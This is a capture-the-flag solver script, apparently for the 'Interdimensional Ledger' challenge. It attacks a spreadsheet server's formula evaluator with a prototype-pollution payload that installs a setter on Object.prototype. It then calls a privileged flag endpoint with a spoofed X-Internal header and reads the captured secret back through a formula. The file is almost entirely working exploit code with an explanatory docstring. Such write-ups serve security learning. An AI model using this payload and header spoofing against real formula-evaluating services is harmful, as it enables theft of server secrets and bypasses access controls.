#!/usr/bin/env python3
"""
Interdimensional Ledger -- solver.

The spreadsheet server evaluates `=` formulas in a persistent JS realm that
also holds a `shared` array. A privileged /api/flag render assigns the real
flag to `secret` via `dst[k] = src[k]`. By installing an accessor
`Object.prototype.secret` whose setter is `shared.push`, the privileged
assignment is captured into `shared`, which an ordinary formula can print.

Everything must ride the same `sid` cookie -- the polluted realm and shared
array are tied to that session, hence a single requests.Session.
"""
import requests

BASE_URL = "http://REDACTED"  # challenge URL

s = requests.Session()


def update_sheet(cells):
    r = s.post(BASE_URL + "/api/sheet", json={"cells": cells}, timeout=10)
    r.raise_for_status()
    return r.json()


# 1. Install Object.prototype.secret as a setter (prototype pollution).
#    constructor -> Object, __proto__ -> Object.prototype in this scope.
install = (
    '=constructor.defineProperty(__proto__,"secret",'
    '{configurable:true,set:shared.push})'
)
print(update_sheet({"A1": install}))

# 2. Trigger the privileged path in the SAME session. Its visible response is
#    the decoy flag{just_a_decoy_keep_digging}, but building its context
#    assigns the real secret -> our setter -> shared.push(realflag).
r = s.get(BASE_URL + "/api/flag", headers={"X-Internal": "1"}, timeout=10)
print("Visible /api/flag response:", r.text)

# 3. Render the persistent shared array to read the captured secret.
result = update_sheet({"A1": '=shared.join("|")'})
print("Leaked values:", result["out"]["A1"])
# Example: |"ASIS{N0w_Th4t_Wa$nT_HaRd!}"|
